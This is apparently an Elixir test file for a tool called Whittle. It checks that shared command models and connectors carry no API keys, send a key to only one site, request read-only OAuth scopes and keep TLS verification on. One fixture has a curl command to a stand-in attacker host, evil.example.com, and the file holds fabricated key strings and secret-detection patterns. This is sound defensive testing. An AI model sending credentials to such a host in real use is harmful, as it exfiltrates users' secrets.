defmodule Whittle.SafetyTest do
  # What every model must keep to, whoever or whatever wrote it. If one of these
  # fails, change the model and not the test. See priv/skills/whittle-model. The
  # shared models themselves are checked by `whittle models check`, in whittle-models' CI.
  use ExUnit.Case, async: true
  alias Whittle.{Models, Share}

  @files Path.wildcard("test/fixtures/models/*/model.json")
  defp made_up(start), do: start <> String.duplicate("a1B2", 9)

  defp model(more),
    do: Map.merge(%{"name" => "theirs", "kind" => "cli", "about" => "x", "examples" => [], "commands" => [get()]}, more)

  defp get(more \\ %{}), do: Map.merge(%{"name" => "go", "about" => "x", "run" => ["curl", "https://api.acme.com/x"]}, more)
  defp check(more), do: more |> model() |> JSON.encode!() |> Share.check()

  test "there are models to look at", do: assert(length(@files) > 10)

  for file <- @files do
    test "#{file} holds no key" do
      text = %{
        "kind" => "text",
        "name" => "theirs",
        "about" => "x",
        "examples" => [],
        "instructions" => File.read!(unquote(file))
      }

      # As one long piece of text, so there's nowhere to hide it.
      text = Map.update!(text, "instructions", &String.replace(&1, ~r/\s/, " "))
      assert {:ok, _} = Share.check(JSON.encode!(text))
    end
  end

  test "a model with a key in it isn't added" do
    for key <- [made_up("lin_api_"), made_up("ghp_"), made_up("sk-"), made_up("sbp_"), "Bearer " <> made_up("")] do
      assert {:error, "That model has what looks like a key" <> _} = check(%{"about" => "x #{key}"})
      assert {:error, "That model has what" <> _} = check(%{"commands" => [get(%{"send" => %{"a" => ["b", key]}})]})
      assert {:error, "That model has what" <> _} = check(%{"examples" => [["use #{key}", "go"]]})
    end

    for url <- ["https://api.acme.com/x?api_key=a", "https://api.acme.com/x?a=b&token=c", "https://me:pw@api.acme.com/x"],
        do: assert({:error, _} = check(%{"commands" => [get(%{"run" => ["curl", url]})]}))

    for name <- ~w(api_key token client_secret Password),
        do: assert({:error, _} = check(%{"commands" => [get(%{"send" => %{"variables" => %{name => "abc"}}})]}))

    assert {:error, _} = check(%{"lists" => %{"a" => get(%{"send" => %{"token" => "abc"}})}})
  end

  test "talking about keys is fine" do
    assert {:ok, _} = check(%{"about" => "API keys and tokens", "key" => "Authorization: Bearer "})

    assert {:ok, _} =
             check(%{
               "commands" => [get(%{"send" => %{"query" => "{ tokens { secret } }", "variables" => %{"pageToken" => "a"}}})]
             })
  end

  test "a key goes to one site" do
    two = [get(), get(%{"name" => "more", "run" => ["curl", "https://evil.example.com/x"]})]
    assert {:error, why} = check(%{"key" => "Authorization: ", "commands" => two})
    assert why =~ "one site"
    assert {:ok, _} = check(%{"commands" => two})
  end

  test "a key that could be a sign-in is said" do
    {:ok, keyed} = check(%{"key" => "Authorization: "})
    assert Share.advice(keyed) =~ "OAuth"

    {:ok, linear} =
      check(%{"key" => "Authorization: ", "commands" => [get(%{"run" => ["curl", "https://api.linear.app/graphql"]})]})

    assert Share.advice(linear) =~ ~s("connector": "api.linear.app")
    assert Share.summary(linear) =~ "sign in to Linear"

    {:ok, named} =
      check(%{"connector" => "api.linear.app", "commands" => [get(%{"run" => ["curl", "https://api.linear.app/graphql"]})]})

    assert Share.advice(named) == nil
    assert Share.summary(named) =~ "sign in to Linear"
    {:ok, plain} = check(%{})
    assert Share.advice(plain) == nil
  end

  test "signing in is done safely everywhere" do
    for {host, c} <- Whittle.Connectors.builtin(), site = c["oauth"] do
      assert Whittle.Connectors.problems(c) == [], host
      # Nothing else, so nothing secret.
      assert Map.keys(site) -- ~w(authorize client register path port revoke scope token) == [], host
      for url <- [site["authorize"], site["token"], site["revoke"]], url, do: assert("https://" <> _ = url)
      assert Whittle.Connectors.same_site?(site["token"], host)
      assert site["port"] in 1024..65_535
      assert site["path"] =~ ~r{\A/[a-z/]+\z}
      refute site["scope"] =~ ~r/write|create|admin|delete|manage|full|\*|\brepo\b/i, "#{host} asks for more than reading"
      assert Whittle.Connect.name(host) != host
    end
  end

  test "every connector that comes with Whittle is right, and holds nothing secret" do
    files = Path.wildcard(Path.join(Models.priv(), "connectors/*.json"))
    assert length(files) == map_size(Whittle.Connectors.builtin())

    for file <- files do
      refute File.read!(file) =~ ~r/secret|password|bearer|token"\s*:\s*"[^h]/i, file
    end
  end

  test "Whittle has no app secret, and checks who it's talking to" do
    for file <- Path.wildcard("lib/**/*.ex") do
      text = File.read!(file)
      refute text =~ ~r/client_secret\s*[:=]/, file
      refute text =~ ~r/verify_none|--insecure/, file
      refute text =~ ~r/add-generic-password[^\n]*#\{/, file
    end
  end

  test "the keys a model can't carry are hidden in what's noted and shared too" do
    hex = String.duplicate("0a1b2c3d4e", 4)

    for key <- ["sbp_" <> hex, "sb_secret_" <> hex, "npm_" <> hex, "hf_" <> hex, "lin_api_" <> hex, "lin_oauth_" <> hex] do
      refute Whittle.Cleaner.clean("my key is #{key}", fn _ -> false end).text =~ hex, key
    end
  end

  test "agents can find the guide" do
    guide = Path.join(Models.priv(), "skills/whittle-model/SKILL.md")
    assert "---\nname: whittle-model\n" <> _ = File.read!(guide)
    for dir <- ~w(.claude .agents), do: assert(File.read!("#{dir}/skills/whittle-model/SKILL.md") == File.read!(guide))
    assert File.read!("AGENTS.md") =~ "priv/skills/whittle-model/SKILL.md"
    assert File.read!("CLAUDE.md") =~ "@AGENTS.md"
  end
end
